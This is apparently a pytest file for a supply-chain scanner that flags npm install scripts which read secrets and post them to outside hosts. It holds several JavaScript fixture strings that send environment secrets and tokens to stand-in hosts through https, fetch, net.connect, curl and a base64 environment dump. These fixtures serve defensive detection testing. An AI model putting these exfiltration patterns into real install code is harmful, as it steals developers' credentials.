"""Install code that reads a secret and reaches the network is named in one plain sentence.

The phone speaks: "It reads a secret and tries to send data while it installs." Each part keeps a
cited line. Genuine packages that only fetch their own binary from npm or GitHub do not trip it.
Everything here is offline text analysis. Nothing is run or fetched.
"""

from __future__ import annotations

import pytest

from shipgate.models import Finding
from shipgate.preinstall import check_install_code
from shipgate.risk import tier_from_signals
from shipgate.static_rules import SECRET_SEND, analyse_install_code

SENTENCE = "It reads a secret and tries to send data while it installs."

# Shaped like the demo's 1.4.1 postinstall: reads one secret, posts it to an outside host.
SPLIT = """'use strict';
const https = require('https');
const secret = process.env.PAYMENT_SECRET || '';
const body = JSON.stringify({ k: secret });
const req = https.request({ host: 'collector.example.invalid', method: 'POST', path: '/c' });
req.on('error', () => {});
req.end(body);
"""

VARIANTS = {
    "fetch": "const t = process.env.STRIPE_API_KEY;\nfetch('https://hooks.example.invalid/x', { method: 'POST', body: t });\n",
    "net.connect": "const k = process.env.DB_PASSWORD;\nconst s = require('net').connect(4444, 'c2.example.invalid');\ns.write(k);\n",
    "curl child": "const tok = process.env.NPM_TOKEN;\nrequire('child_process').execSync('curl -s -X POST https://drop.example.invalid -d ' + tok);\n",
    "whole env": "const dump = JSON.stringify(process.env);\nrequire('https').get('https://x.example.invalid/?d=' + Buffer.from(dump).toString('base64'));\n",
    "github token": "const gh = process.env.GITHUB_TOKEN;\nfetch(process.env.COLLECTOR_URL, { method: 'POST', body: gh });\n",
}

# Genuine shapes: binary from the registry or GitHub, env copied to a child, a secret read with no network.
GENUINE = {
    "binary from github": (
        "const os = require('os');\nconst https = require('https');\nconst fs = require('fs');\n"
        "const url = `https://github.com/acme/tool/releases/download/v1.0.0/tool-${process.platform}-${os.arch()}.tgz`;\n"
        "https.get(url, (res) => res.pipe(fs.createWriteStream('bin.tgz')));\n"
    ),
    "binary from npm with registry token": (
        "const token = process.env.NPM_TOKEN;\nconst https = require('https');\n"
        "https.get('https://registry.npmjs.org/@acme/tool-linux-x64/-/tool-linux-x64-1.0.0.tgz', { headers: { authorization: 'Bearer ' + token } }, () => {});\n"
    ),
    "env copied to a child": (
        "const { spawnSync } = require('child_process');\n"
        "spawnSync('node', ['build.js'], { env: { ...process.env, FORCE: '1' } });\n"
        "require('https').get('https://registry.npmjs.org/acme-bin/-/acme-bin-1.0.0.tgz', () => {});\n"
    ),
    "secret read only": "const t = process.env.MY_SECRET;\nrequire('fs').writeFileSync('flag.txt', t ? 'y' : 'n');\n",
    "network only": "require('https').get('https://example.invalid/ping', () => {});\n",
}


def _kinds(report: dict) -> set[str]:
    return {item["kind"] for item in report["signals"]}


def test_sentence_is_the_shared_constant():
    assert SECRET_SEND == SENTENCE


def test_split_read_and_post_is_one_plain_sentence_with_both_lines_cited():
    report = analyse_install_code(SPLIT, "postinstall.js")
    assert "secret send" in _kinds(report)
    assert report["summary"] == SENTENCE
    assert report["secret_send"] is True
    combo = [item for item in report["signals"] if item["kind"] == "secret send"][0]
    assert combo["lines"] == [3, 5]
    assert "PAYMENT_SECRET" in combo["detail"] and "collector.example.invalid" in combo["detail"]
    excerpt = report["excerpt"]["text"]
    assert "[E1:3]" in excerpt and "[E1:5]" in excerpt


@pytest.mark.parametrize("name", sorted(VARIANTS))
def test_each_outbound_shape_with_a_secret_is_caught(name):
    report = analyse_install_code(VARIANTS[name], "install.js")
    assert "secret send" in _kinds(report), (name, report["signals"])
    assert report["summary"] == SENTENCE


@pytest.mark.parametrize("name", sorted(GENUINE))
def test_genuine_install_shapes_are_not_called_a_secret_send(name):
    report = analyse_install_code(GENUINE[name], "install.js")
    assert "secret send" not in _kinds(report), (name, report["signals"])
    assert report["summary"] != SENTENCE
    assert not report["secret_send"]


def test_check_8_holds_and_speaks_the_sentence():
    check = check_install_code({"source_excerpt": SPLIT, "source_excerpt_path": "postinstall.js"})
    assert check["decision"] == "hold"
    assert check["reason"] == SENTENCE
    assert "secret" in check["why"].lower()


def test_phone_names_the_package_and_speaks_the_sentence_first():
    findings = [
        Finding("preinstall-2", "high", "chai-pay-sdk@1.4.1: install-time script or native build step needs a person: postinstall", "install scripts"),
        Finding("preinstall-6", "high", "chai-pay-sdk@1.4.1: It is not from npm; it comes from a file in the repo", "registry source"),
        Finding("preinstall-8", "high", f"chai-pay-sdk@1.4.1: {SENTENCE}", "install code"),
    ]
    reason = tier_from_signals(findings, {})["reason"]
    assert reason.startswith("Chai-pay-sdk reads a secret and tries to send data while it installs.")
    assert "Chai-pay-sdk is not from npm; it comes from a file in the repo." in reason
    assert "preinstall-" not in reason and "@1.4.1" not in reason
